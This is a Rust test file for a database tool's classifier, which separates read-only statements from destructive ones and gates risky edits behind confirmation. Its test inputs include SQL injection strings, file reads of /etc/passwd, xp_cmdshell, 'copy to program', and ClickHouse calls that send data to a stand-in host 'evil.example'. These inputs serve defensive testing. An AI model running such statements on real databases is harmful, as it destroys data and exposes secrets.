//! Tries to get a writing statement past the classifier.

use super::{Author, Class, classify, count_statement, is_plain_condition, words::without_values};
use crate::{
    connections::{Connection, Environment},
    db::Engine::{self, *},
    undo::Outlook,
};

fn assert_class(expected: Class, engine: Engine, statements: &[&str]) {
    let wrong: Vec<_> =
        statements.iter().filter(|statement| classify(engine, statement) != expected).collect();
    assert!(wrong.is_empty(), "{engine:?}, not {expected:?}: {wrong:#?}");
}

const SQL: [Engine; 5] = [Postgres, MySql, ClickHouse, Sqlite, SqlServer];

#[test]
fn everyday_reading_is_not_held_up() {
    for engine in SQL {
        assert_class(
            Class::Reads,
            engine,
            &[
                "select 1",
                "SELECT * FROM shop.orders WHERE note = 'delete; drop table x' -- update it\n LIMIT 5;",
                "select a.id, count(*) from a join b on (a.id = b.id) group by a.id having count(*) > 1 order by 2",
                "with t as (select 1 as x) select * from t where x in (1, 2) and exists (select 1 from t)",
                "with t(x, y) as (select 1, 2), u (z) as (select 3) select max(x), coalesce(y, 0) from t, u group by y",
                "select t.\"update\", case when (a > 1) then (2) else (3) end from t",
                "select cast(a as decimal(10, 2)), row_number() over (partition by b order by c) from t",
                "select 1 /* drop table t */; select 2",
            ],
        );
    }
    assert_class(
        Class::Reads,
        Postgres,
        &[
            "select data->>'a', x::numeric(10,2), now() - interval '1 day' from t where tags && array['a']",
            "select * from generate_series(1, 3) as g(n)",
            "select * from generate_series(1, 3) g(n), lateral (select n) as x(m)",
            "select * from (values (1, 'a')) v(id, name)",
            "select count(*) filter (where a > 1) over (partition by b) from t",
            "select sum(x) over (order by y) from t",
            "select $$ delete from t $$, $a$ $$; drop $a$, e'it\\'s; delete', $1",
            "select a$b$ from t",
            "/* one /* two */ delete */ select 1",
            "show search_path",
            "table orders",
            "explain delete from orders",
            "explain insert into orders (id) values (1)",
            "explain (costs off, format json) select * from orders",
            "explain analyze select * from orders",
            "explain (analyze, buffers) (select 1)",
            "select pg_catalog.format_type(atttypid, atttypmod) from pg_attribute",
            "select distinct on (a) a, b from t",
            "select x from t order by embedding <-> '[1,2]'::vector(2) limit 5",
        ],
    );
    assert_class(
        Class::Reads,
        MySql,
        &[
            "show create table orders",
            "show tables",
            "describe orders",
            "explain orders",
            "explain format=tree select 1",
            "select `delete`, \"drop\", 'it\\'s' from t # drop",
            "select 1--1",
            "select if(a, 'x', 'y'), group_concat(b separator ', '), replace(c, 'a', 'b') from t",
            "select date_sub(now(), interval 1 day)",
        ],
    );
    assert_class(
        Class::Reads,
        ClickHouse,
        &[
            "select sumIf(a, b > 1), uniqExactIfMerge(c), quantile(0.9)(d) from t final prewhere x = 1",
            "select * from numbers(10) settings max_threads = 1",
            "exists table t",
            "describe table t",
            "explain pipeline select 1",
            "select toStartOfHour(t) as h, `a\\`b` from events array join tags",
        ],
    );
    assert_class(
        Class::Reads,
        Sqlite,
        &[
            "pragma table_info(orders)",
            "explain query plan select 1",
            "select [a;b] from t where a like 'x\\_' escape '\\'",
        ],
    );
    assert_class(
        Class::Reads,
        SqlServer,
        &["select top (5) [drop] from t with (nolock)", "select len(a) from [x]]; delete]"],
    );
}

#[test]
fn nothing_that_writes_passes_as_reading() {
    let mut passed = Vec::new();
    for engine in SQL {
        for statement in [
            "",
            "-- only a comment",
            "delete from t",
            "drop table t",
            "truncate t",
            "truncate table t",
            "update t set a = 1",
            "select 1; drop table t",
            "select 1;;/**/;DELETE FROM t",
            "with x as (delete from t returning *) select * from x",
            "with x as (insert into t values (1) returning *) select * from x",
            "with x as (select 1) update t set a = 1",
            "with x as (select 1) delete from t",
            "select * into t2 from t",
            "select * from t for update",
            "select my_function(1)",
            "select shop.my_function(1)",
            "select \"my_function\"(1)",
            "select my_function /* x */ (1)",
            "select my_function\n(\n1)",
            "select count(*), Evil(1) from t",
            "select 1 from t where evil(a) = 1",
            "select distinct on (a) evil(b) from t",
            "select 1 operator(pg_catalog.+) evil(2)",
            "with t(x) as (select evil(1)) select * from t",
            "select * from evil(1) as (x int)",
            "select * from evil(1) as t(x int)",
            "select 'unfinished ; delete from t",
            "select /* unfinished ; delete from t",
            "select \"unfinished ; delete from t",
            "select 1\r; delete from t",
            "select 1 -- x\rdelete from t",
            "select 1\0; delete from t",
            "select\u{a0}1",
            "select 1) ; delete from t; (select 1",
            "(select 1",
            "call evil()",
            "exec evil",
            "do $$ begin delete from t; end $$",
            "begin",
            "commit",
            "rollback",
            "set transaction read write",
            "begin read write; delete from t",
            "set session default_transaction_read_only = off",
            "reset all",
            "discard all",
            "copy t to program 'sh'",
            "copy t from '/etc/passwd'",
            "grant all on t to public",
            "vacuum full t",
            "lock table t",
            "prepare x as delete from t",
            "execute x",
            "listen x",
            "analyse",
            "merge into t using u on (a = b) when matched then delete",
            "explain analyze delete from t",
            "explain analyze update t set a = 1",
            "explain (analyze) delete from t",
            "explain (analyze true, costs) insert into t values (1)",
            "explain (analyze off) update t set a = 1; delete from t",
            "explain analyze create table x as select 1",
            "explain analyze with x as (delete from t returning 1) select 1",
            "explain select evil()",
            "explain",
            "explain 'x' select 1",
            "\u{feff}select 1",
            "1INTO",
            "select 1into x",
            "select 0x1into x",
            "select 1.into x",
            "select 1e5into x",
        ] {
            if classify(engine, statement) == Class::Reads {
                passed.push((engine, statement));
            }
        }
    }
    assert!(passed.is_empty(), "{passed:#?}");
    assert_destroys(
        Postgres,
        &[
            "select set_config('default_transaction_read_only', 'off', false)",
            "select pg_catalog.set_config('transaction_read_only', 'off', false)",
            "select \"set_config\"('a', 'b', false)",
            "select U&\"set\\005fconfig\"('a', 'b', false)",
            "select U&\"\\0070g_authid\" from t",
            "select U&\"\\0070g_authid\" from t",
            "select nextval('s')",
            "select setval('s', 1)",
            "select lo_unlink(1)",
            "select lo_export(1, '/tmp/x')",
            "select * from dblink('x', 'delete from t') as (a int)",
            "select dblink_exec('delete from t')",
            "select query_to_xml('delete from t', true, true, '')",
            "select pg_read_file('/etc/passwd')",
            "select pg_terminate_backend(pid) from pg_stat_activity",
            "select pg_terminate_backend(1), 2",
            "select pg_reload_conf()",
            "select pg_logical_emit_message(true, 'a', 'b')",
            "select \"values\"(1)",
            "select \"LOWER\"('a')",
            "select public.lower('a')",
            "select evil.pg_catalog.lower('a')",
            "select over(1)",
            "select filter(1)",
            "select key(1)",
            "select sets(1)",
            "select 'a\\'; delete from t; --'",
            "select 'a' 'b\\' ; delete from t --'",
            "select $a$ $b$; delete from t; $a$; delete from t",
            "select $$ x",
            "select a from t where (a) filter(1)",
            "notify x",
            "refresh materialized view x",
            "security label on table t is 'x'",
            "select /*+ Set(default_transaction_read_only off) */ 1",
            "select e'\\\\'; delete from t --'",
        ],
    );
    assert_destroys(
        MySql,
        &[
            "/*! delete from t */",
            "select 1 /*!50000 ; delete from t */",
            "select 1 /*!into outfile '/tmp/x' */",
            "select 1 /*M! into outfile '/tmp/x' */",
            "select 1 /*! */",
            "select * from t into outfile '/tmp/x'",
            "select a into dumpfile '/tmp/x' from t",
            "select a into @x from t",
            "table t into outfile '/tmp/x'",
            "select load_file('/etc/passwd')",
            "select get_lock('a', 1)",
            "select `lower`(1)",
            "select sys.evil(1)",
            "select /*+ SET_VAR(sql_mode = '') */ 1",
            "select 'a\\\\'; delete from t; -- '",
            "select \"a\\\"; delete from t; -- \"",
            "select 1 --2\n; delete from t",
            "replace into t values (1)",
            "replace t values (1)",
            "handler t open",
            "load data infile 'x' into table t",
            "desc analyze delete from t",
            "analyze table t",
            "optimize table t",
            "flush tables",
            "kill 5; delete from t",
            "select next value for s",
            "start transaction read write",
            "delimiter //",
            "select $$ 1 $$",
        ],
    );
    assert_destroys(
        ClickHouse,
        &[
            "select * from url('http://evil.example', 'CSV')",
            "select * from remote('evil.example', db.t)",
            "select * from file('x')",
            "select file('x')",
            "select * from mysql('h', 'd', 't', 'u', 'p')",
            "select * from executable('sh', 'CSV', 'a int')",
            "describe table url('http://evil.example')",
            "select 1 into outfile 'x'",
            "select 1 settings readonly = 0",
            "insert into function file('x') select 1",
            "insert into table function url('http://evil.example') select 1",
            "select a ? b : evil(c) from t",
            "select 1 # x\n; drop table t",
            "select 1 // x",
            "select 'a\\'; drop table t; --'; drop table t",
            "/* a /* b */ select 1 */",
            "optimize table t final",
            "system shutdown",
            "alter table t delete where 1",
            "alter table t update a = 1 where 1",
            "attach table t",
            "detach table t",
            "kill mutation where 1",
            "kill query where 1",
        ],
    );
    assert_destroys(
        Sqlite,
        &[
            "pragma journal_mode = delete",
            "pragma writable_schema = 1",
            "pragma table_info(t); pragma writable_schema = 1",
            "pragma journal_mode",
            "attach 'x' as y",
            "select load_extension('x')",
            "insert or replace into t values (1)",
            "vacuum into 'x'",
            "select writefile('x', 'y')",
        ],
    );
    assert_destroys(
        SqlServer,
        &[
            "select 1 delete from t",
            "select 1 exec xp_cmdshell 'x'",
            "select 1 waitfor delay '1'",
            "select 1 commit",
            "select 1 set implicit_transactions off",
            "sp_who",
            "select * from openrowset('a', 'b', 'c')",
            "select * from openquery(x, 'delete from t')",
            "select 1 use master",
            "select next value for s",
            "select dbo.evil(1)",
            "select [evil](1)",
            "select [a]]; delete from t; --] from t; delete from t",
        ],
    );
}

fn assert_destroys(engine: Engine, statements: &[&str]) {
    assert_class(Class::Destroys, engine, statements);
}

#[test]
fn only_pinned_updates_and_additions_are_mere_changes() {
    assert_class(
        Class::Changes,
        Postgres,
        &[
            "INSERT INTO \"public\".\"orders\" (\"id\", \"note\") VALUES ('1', E'a\\\\b')",
            "insert into orders default values",
            "insert into t (a) values (1) on conflict (a) do update set a = excluded.a",
            "insert into t select * from u",
            "UPDATE \"public\".\"t\" SET \"a\" = NULL WHERE \"id\" = '7'::bigint AND \"b\" = 'x'::character varying(10)",
            "update t set a = 1 where id = 7 returning id",
            "create table t (id int primary key, a varchar(20) default now(), foreign key (a) references u (b) on delete cascade)",
            "create unique index concurrently if not exists i on t (lower(a))",
            "create table a as select lower(b) from c",
            "create view v as select 1",
            "alter table only public.t add column a int, add constraint c check (a > 1)",
            "comment on table t is 'x'",
            "select pg_terminate_backend(42)",
            "select pg_cancel_backend(42);",
            "select 1; insert into t values (1)",
        ],
    );
    assert_class(
        Class::Changes,
        MySql,
        &[
            "UPDATE `shop`.`t` SET `a` = X'00' WHERE `id` = -5 AND `b` = X'0102'",
            "insert ignore into t (a) values (1) on duplicate key update a = values(a)",
            "kill 42",
            "kill query 42",
        ],
    );
    assert_class(
        Class::Changes,
        ClickHouse,
        &["insert into t (a) values (1)", "kill query where query_id = 'a' sync"],
    );
    assert_destroys(
        Postgres,
        &[
            "update t set a = 1 where true",
            "update t set a = 1 where 1 = 1",
            "update t set a = 1 where a = a",
            "update t set a = 1 where id = 1 or true",
            "update t set a = 1 where true = 1",
            "update t set a = 1 where id > 1",
            "update t set a = 1 where not id = 1",
            "update t set a = (select 1 where 1 = 1)",
            "update t set a = evil() where id = 1",
            "update t set a = 1 from u where t.id = 1",
            "delete from t where id = 1",
            "insert into t with x as (update u set a = 1 returning *) select * from x",
            "insert into t with x as (delete from u returning *) select * from x",
            "insert into t select evil()",
            "insert into t values (evil())",
            "create or replace view v as select 1",
            "create function f() returns int language sql as 'delete from t'",
            "create trigger x after insert on t execute function f()",
            "create rule r as on insert to t do delete from u",
            "create table t as select evil()",
            "create table t as execute x",
            "create extension dblink",
            "create role x superuser",
            "create temp table t on commit drop as with x as (delete from u returning *) select * from x",
            "alter table t drop column a",
            "alter table t drop add",
            "alter table t disable trigger add",
            "alter table t add a int, drop b",
            "alter table t alter a type text",
            "alter table t rename a to b",
            "alter table t rename add to b",
            "alter table t",
            "alter system set x = 1",
            "insert into t values (1); delete from t",
            "select 1; update t set a = 1",
        ],
    );
}

#[test]
fn other_languages_are_read_too() {
    assert_class(Class::Reads, Redis, &["GET a", "hgetall user:1", "CONFIG GET maxmemory", "memory usage a"]);
    assert_class(
        Class::Changes,
        Redis,
        &["SET a b", "HSET a b c", "EXPIRE a 5", "CLIENT KILL ID 42", "copy a b"],
    );
    assert_destroys(
        Redis,
        &[
            "",
            "FLUSHALL",
            "del a",
            "\"FLUSHALL\"",
            "'GET' a",
            "\\x46LUSHALL",
            "GET a\nFLUSHALL",
            "GET a\r\nFLUSHALL",
            "CONFIG SET dir /tmp",
            "CONFIG REWRITE",
            "EVAL x 0",
            "FUNCTION FLUSH",
            "CLIENT KILL TYPE normal",
            "COPY a b REPLACE",
            "MEMORY PURGE",
            "GETDEL a",
            "RENAME a b",
            "MULTI",
            "SORT a STORE b",
            "GEORADIUS a 1 1 1 km STORE b",
            "MODULE LOAD x",
            "DEBUG SLEEP 1",
        ],
    );
    assert_class(
        Class::Reads,
        Qdrant,
        &["GET /collections", "post /collections/a/points/query\n{\"limit\": 1}", "GET /collections/a?x=1"],
    );
    assert_class(Class::Changes, Qdrant, &["PUT /collections/a/points?wait=true\n{}"]);
    assert_destroys(
        Qdrant,
        &[
            "",
            "DELETE /collections/a",
            "POST /collections/a/points/delete {}",
            "POST /collections/a/points/x/../delete {}",
            "POST /collections/a/points/%64elete {}",
            "GET /collections {}",
            "GET collections",
            "POST /collections//a/points/query {}",
        ],
    );
    assert_class(
        Class::Reads,
        Elasticsearch,
        &["GET /", "GET /a/_doc/1", "post /a/_search {}", "POST /_count", "GET /_cat/indices?h=index"],
    );
    assert_class(
        Class::Changes,
        Elasticsearch,
        &["PUT /a {}", "PUT /a/_doc/1 {}", "POST /a/_doc {}", "POST /a/_update/1?refresh=true {}"],
    );
    assert_destroys(
        Elasticsearch,
        &[
            "",
            "DELETE /a",
            "HEAD /a",
            "GET a",
            "PUT /_cluster/settings {}",
            "POST /_bulk {}",
            "POST /a/_delete_by_query {}",
            "POST /a/_doc/_search/x {}",
            "POST /_doc/_search {}",
            "POST /a/_search/../_doc {}",
            "POST /%5Fdoc/_search {}",
            "GET /a/_refresh",
            "GET /a/%5Frefresh",
            "GET /_flush/synced",
        ],
    );
    assert_class(
        Class::Reads,
        Cassandra,
        &[
            " select * from a where id = 5c56c793-69f3-4fbf-87e6-c4bf54c28c26",
            "-- DROP\nSELECT 1",
            "/* DROP */ // x\n describe tables",
            "select-- x",
        ],
    );
    assert_class(
        Class::Changes,
        Cassandra,
        &[
            "INSERT INTO a (id) VALUES (1)",
            "UPDATE a SET b = 2 WHERE id = 1",
            "CREATE TABLE a (id int PRIMARY KEY)",
        ],
    );
    assert_destroys(
        Cassandra,
        &[
            "",
            "-- SELECT",
            "/* SELECT",
            "/* SELECT */ TRUNCATE a",
            "-- SELECT\nDROP TABLE a",
            "DELETE FROM a WHERE id = 1",
            "BEGIN BATCH DELETE FROM a WHERE id = 1 APPLY BATCH",
            "ALTER TABLE a DROP b",
            "CREATE OR REPLACE FUNCTION a.f (x int) RETURNS int",
            "INSERT INTO a (id) VALUES (1) USING TTL 5",
        ],
    );
    assert_class(
        Class::Reads,
        MongoDb,
        &[
            r#"{"find": "users", "filter": {"delete": "x"}}"#,
            r#"{"explain": {"find": "users"}}"#,
            r#"{"aggregate": "users", "pipeline": [{"$match": {}}], "cursor": {}}"#,
        ],
    );
    assert_class(
        Class::Changes,
        MongoDb,
        &[
            r#"{"insert": "users", "documents": [{"a": 1}]}"#,
            r#"{"update": "users", "updates": [{"q": {"_id": {"$oid": "65f1a5c2e4b0a1b2c3d4e5f6"}}, "u": {"$set": {"a": 1}}}]}"#,
            r#"{"killOp": 1, "op": 5}"#,
        ],
    );
    assert_destroys(
        MongoDb,
        &[
            "",
            "{}",
            "[1]",
            r#"{"drop": "users"}"#,
            r#"{"drop": "users", "find": "users"}"#,
            r#"{"delete": "users", "deletes": [{"q": {}, "limit": 0}]}"#,
            r#"{"aggregate": "users", "pipeline": [{"$out": "other"}], "cursor": {}}"#,
            r#"{"aggregate": "users", "pipeline": [{"$facet": {"a": [{"\u0024merge": "x"}]}}], "cursor": {}}"#,
            r#"{"find": "users", "filter": {"$where": "sleep(1)"}}"#,
            r#"{"explain": {"delete": "users"}}"#,
            r#"{"update": "users", "updates": [{"q": {}, "u": {"$set": {"a": 1}}}]}"#,
            r#"{"update": "users", "updates": [{"q": {"_id": {"$ne": 1}}, "u": {"$set": {"a": 1}}}]}"#,
            r#"{"update": "users", "updates": [{"q": {"_id": 1}, "u": {"$set": {"a": 1}}, "multi": true}]}"#,
            r#"{"find": "users"} {"drop": "users"}"#,
        ],
    );
}

#[test]
fn a_filter_is_one_condition() {
    for engine in SQL {
        for filter in [
            "a = 1",
            "a = 1 or (b = 'x)' and c in (1, 2)) -- note",
            "exists (select 1 from t)",
            "lower(a) = 'x'",
        ] {
            assert!(is_plain_condition(engine, filter), "{engine:?}: {filter}");
        }
        for filter in [
            "",
            "1 = 1); delete from t; --",
            "1 = 1) or (1 = 1",
            "a = 1;",
            "; a = 1",
            "a = 1; delete from t",
            "a = 'x",
            "a = 1 /*",
            "evil(a)",
            "a in (delete from t returning 1)",
        ] {
            assert!(!is_plain_condition(engine, filter), "{engine:?}: {filter}");
        }
    }
}

#[test]
fn counts_only_what_it_understands() {
    let count = |statement| count_statement(Postgres, statement);
    assert_eq!(count("DELETE FROM shop.orders").unwrap(), "SELECT count(*) FROM shop.orders");
    assert_eq!(
        count("update \"T\" set a = 1 where b > 'x;' ;").unwrap(),
        "SELECT count(*) FROM \"T\" WHERE (b > 'x;' \n)"
    );
    for refused in [
        "delete from t using u where t.id = u.id",
        "update t set a = (select 1 where 1 = 1) where b = 1",
        "update t x set a = 1 where b = 1",
        "update t as x set a = 1",
        "update t set a = 'where'",
        "delete from t where evil(a)",
        "delete from t; delete from u",
        "delete from only t",
        "drop table t",
        "select 1",
    ] {
        assert_eq!(count(refused), None, "{refused}");
    }
}

#[test]
fn the_log_has_no_values() {
    let logged = without_values(
        Postgres,
        "update \"shop\".t set a = 'geheim', b = 42 where id = $$geheim$$ -- geheim",
    );
    assert_eq!(logged, "update \"shop\".t set a = ?, b = ? where id = ?");
    for (engine, statement) in [
        (Postgres, "insert into t values ('geheim"),
        (Cassandra, "insert into t (id, a) values (5c56c793-69f3-4fbf-87e6-c4bf54c28c26, 'geheim')"),
        (Cassandra, "// geheim\n/* geheim */ select 'geheim'"),
        (Elasticsearch, "PUT /a/_doc/1?routing=geheim\n{\"a\": \"geheim\"}"),
        (Redis, "SET user:geheim geheim"),
        (Redis, "\"geheim\" x"),
        (Qdrant, "PUT /collections/a/points?key=geheim\n{\"payload\": \"geheim\"}"),
        (MongoDb, r#"{"insert": "users", "documents": [{"a": "geheim"}]}"#),
        (MongoDb, r#"{"insert": "users", "documents": "geheim"#),
    ] {
        assert!(
            !without_values(engine, statement).to_lowercase().contains("geheim"),
            "{engine:?}: {statement}"
        );
    }
}

#[test]
fn a_digest_tells_statements_apart() {
    let digest = |statements: &[&str]| {
        let mut digest = super::StatementDigest::default();
        statements.iter().for_each(|statement| digest.add(statement));
        digest.finish()
    };
    assert_eq!(digest(&["a", "bc"]), digest(&["a", "bc"]));
    assert_ne!(digest(&["a", "bc"]), digest(&["ab", "c"]));
    assert_ne!(digest(&["a", "bc"]), digest(&["bc", "a"]));
}

#[test]
fn only_a_small_edit_of_a_person_in_the_grid_takes_one_step() {
    let edit = |statement: &str, rows, table: Option<&str>, author| super::Change {
        statements: vec![statement.to_owned()],
        rows,
        table: table.map(str::to_owned),
        undo: super::Undo::RolledBack,
        author,
        outlook: Outlook::no_records_yet(Postgres),
        more: None,
    };
    let place = |environment| {
        let connection = Connection { environment, ..Connection::new("Test".into(), String::new()) };
        super::Place::new(connection, "shop".into())
    };
    let staging = place(Some(Environment::Staging));
    let needs_two = |change: super::Change| change.needs_two_steps(Postgres, &staging);
    const UPDATE: &str = r#"UPDATE "items" SET "name" = 'a' WHERE "id" = '1'"#;
    const DELETE: &str = r#"DELETE FROM "items" WHERE "id" = '1'"#;
    const CREATE: &str = "CREATE TABLE a (id int)";

    assert!(!needs_two(edit(UPDATE, Some(1), Some("items"), Author::Person)));
    assert!(!needs_two(edit(UPDATE, Some(100), Some("items"), Author::Person)));
    assert!(needs_two(edit(UPDATE, Some(101), Some("items"), Author::Person)), "too many rows");
    assert!(needs_two(edit(UPDATE, None, Some("items"), Author::Person)), "nobody knows how many rows");
    assert!(needs_two(edit(UPDATE, Some(1), None, Author::Person)), "typed, not from the grid");
    assert!(needs_two(edit(UPDATE, Some(1), Some("items"), Author::Assistant)), "from Claude");
    assert!(needs_two(edit(UPDATE, Some(1), Some("items"), Author::Client("x".into()))), "from a client");
    assert!(needs_two(edit(DELETE, Some(1), Some("items"), Author::Person)), "deletes");

    // A development database asks nobody twice and for no name.
    let development = place(Some(Environment::Development));
    let from_client = edit("DROP TABLE items", None, None, Author::Client("x".into()));
    assert!(!from_client.needs_two_steps(Postgres, &development));
    assert!(from_client.name_to_type(Postgres, &development).is_none());

    // On production what Claude or a client wrote always needs the name of the connection, also when it only adds.
    let production = place(Some(Environment::Production));
    for author in [Author::Assistant, Author::Client("x".into())] {
        assert_eq!(
            edit(CREATE, None, None, author).name_to_type(Postgres, &production).as_deref(),
            Some("Test")
        );
    }

    let small = edit(UPDATE, Some(1), Some("items"), Author::Person);
    assert!(small.needs_two_steps(Postgres, &place(Some(Environment::Production))));
    assert!(small.needs_two_steps(Postgres, &place(None)), "nobody marked it");
    let without_transaction =
        |rows| super::Change { undo: super::Undo::Stays, rows: Some(rows), ..small.clone() };
    assert!(!needs_two(without_transaction(1)), "one statement cannot stop halfway");
    assert!(needs_two(without_transaction(2)));

    let typed = |statement| edit(statement, None, None, Author::Person);
    assert!(!needs_two(typed(CREATE)), "a new table loses nothing");
    assert!(typed(CREATE).name_to_type(Postgres, &staging).is_none());
    assert!(!needs_two(typed("CREATE TABLE a (id int); CREATE INDEX b ON a (id)")));
    assert!(needs_two(typed("CREATE TABLE a (id int); UPDATE b SET c = 1 WHERE id = 1")));
    assert!(needs_two(typed("CREATE TABLE a (id int); DROP TABLE b")));
    assert!(needs_two(typed("CREATE OR REPLACE VIEW a AS SELECT 1")), "replaces the old one");
    assert!(needs_two(edit(CREATE, None, None, Author::Assistant)), "from Claude");
    assert!(typed(CREATE).needs_two_steps(Postgres, &place(Some(Environment::Production))));
}
